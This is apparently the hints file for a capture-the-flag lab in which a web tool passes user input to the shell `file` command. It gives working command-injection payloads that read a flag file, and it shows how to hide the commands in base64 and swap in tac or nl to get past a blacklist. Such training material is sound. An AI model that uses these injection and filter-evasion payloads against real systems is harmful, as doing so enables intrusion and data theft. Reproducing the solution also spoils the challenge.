# Command Archaeology - Progressive Hints

This challenge includes a built-in hint system accessible through the web interface. Here are all the hints for reference:

## Hint 1 - Understanding the Input
**Question:** Where is the vulnerability?

**Answer:** The 'file' command can accept multiple arguments. Try adding more arguments to the command!

**What this means:** The application runs `file [your_input]` in a shell. You can provide multiple arguments separated by spaces. Try: `sample.txt document.txt`

---

## Hint 2 - Command Substitution
**Question:** How do I run other commands?

**Answer:** In bash, you can run commands inside other commands using $(...). Try: sample.txt $(whoami)

**What this means:** 
- The `$(...)` syntax in bash executes the command inside and replaces it with the output
- Example: `sample.txt $(whoami)` becomes `sample.txt root` (or whatever user is running)
- This is called "command substitution"

Example to test:
```bash
Input: sample.txt $(whoami)
Result: Should show the username in the output
```

---

## Hint 3 - Locating the Flag
**Question:** What file should I read?

**Answer:** The flag is in /app/data/secret_flag.txt. Can you use command substitution to read it?

**What this means:** 
- You know the flag location: `/app/data/secret_flag.txt`
- You know how to run commands: `$(command)`
- Combine them! Try to read the file using a command

---

## Hint 4 - Reading Files
**Question:** How do I read a file in bash?

**Answer:** Use the 'cat' command inside command substitution: sample.txt $(cat /app/data/secret_flag.txt)

**What this means:** 
- `cat` is a Unix command that reads and displays file contents
- Combine it with command substitution: `$(cat filename)`
- The full payload: `sample.txt $(cat /app/data/secret_flag.txt)`

---

## Hint 5 - Complete Solution
**Question:** I still can't get it to work!

**Answer:** Full payload: sample.txt $(cat /app/data/secret_flag.txt)

**What this means:** Here's exactly what to do:

1. Go to the challenge webpage
2. In the filename input field, enter exactly:
   ```
   sample.txt $(cat /app/data/secret_flag.txt)
   ```
3. Click "Analyze File"
4. The flag will appear in the output!

---

## Additional Tips

### Testing Your Payload
Start with simple tests to verify command substitution works:
- `sample.txt $(whoami)` - Should show the username
- `sample.txt $(pwd)` - Should show current directory
- `sample.txt $(ls)` - Lists files in the directory

### Encoding in Python
```python
import base64
command = "tac /app/data/secret_flag.txt"
encoded = base64.b64encode(command.encode()).decode()
print(encoded)
```

### Encoding Online
Use online base64 encoders:
- https://www.base64encode.org/
- Just encode your command and use it in the payload

### Why Base64?
Base64 encoding uses only alphanumeric characters, `+`, `/`, and `=`. This means:
- No spaces (replaced with encoded characters)
- No special shell characters
- Keywords like 'cat', 'flag', 'txt' are obfuscated
- Bypasses simple string-matching blacklists

### Understanding the Payload
```
sample.txt $(base64 -d<<<dGFjIC9hcHAvZGF0YS9zZWNyZXRfZmxhZy50eHQK)
```

Breaking it down:
1. `sample.txt` - A valid filename to satisfy the 'file' command
2. `$(...)` - Command substitution (executes the command inside)
3. `base64 -d` - Decode base64 input
4. `<<<...` - Here-string operator (feeds the encoded string to base64)
5. The decoded result is: `tac /app/data/secret_flag.txt`
6. This gets executed and its output becomes part of the file command

Final execution:
```bash
file sample.txt [output of tac command]
```

The tac command reads and outputs the flag, which then appears in the result!

---

## Common Pitfalls

### 1. Forgetting the Initial Filename
❌ Wrong: `$(base64 -d<<<...)`
✅ Correct: `sample.txt $(base64 -d<<<...)`

The 'file' command needs at least one argument.

### 2. Using Blocked Commands
❌ Wrong: `cat /app/data/secret_flag.txt`
✅ Correct: `tac /app/data/secret_flag.txt` or `nl /app/data/secret_flag.txt`

Check the blacklist and use alternatives.

### 3. Incorrect Base64 Syntax
❌ Wrong: `$(base64 -d "..."`
❌ Wrong: `$(echo "..." | base64 -d)`
✅ Correct: `$(base64 -d<<<...)`

The `<<<` here-string is the cleanest syntax.

### 4. Including Newlines in Encoding
When encoding manually, be aware that `echo` adds a newline:
```bash
echo "command" | base64     # Includes newline
printf "command" | base64   # No newline
```

Either works for this challenge, but good to know!

### 5. Not URL Encoding (for curl users)
If using curl or API testing tools, you might need to escape special characters in JSON:
```bash
curl -X POST http://localhost:8087/api/analyze \
  -H "Content-Type: application/json" \
  -d '{"filename":"sample.txt $(base64 -d<<<encoded_here)"}'
```

---

## Still Stuck?

If you've read all hints and still can't solve it:

1. **Verify the basics work:**
   - Can you access http://localhost:8087?
   - Does `sample.txt` give you output?
   - Does `sample.txt $(whoami)` work?

2. **Test your encoding:**
   - Encode a simple command like `whoami`
   - Use it in the payload
   - See if it executes

3. **Check the alternative commands:**
   - Try `tac`, `nl`, `strings` instead of `cat`
   - Make sure you're using `/app/data/secret_flag.txt` as the path

4. **Review the writeup:**
   - Check `writeup.txt` for the complete solution
   - Multiple solutions are documented there

Good luck! 🚀
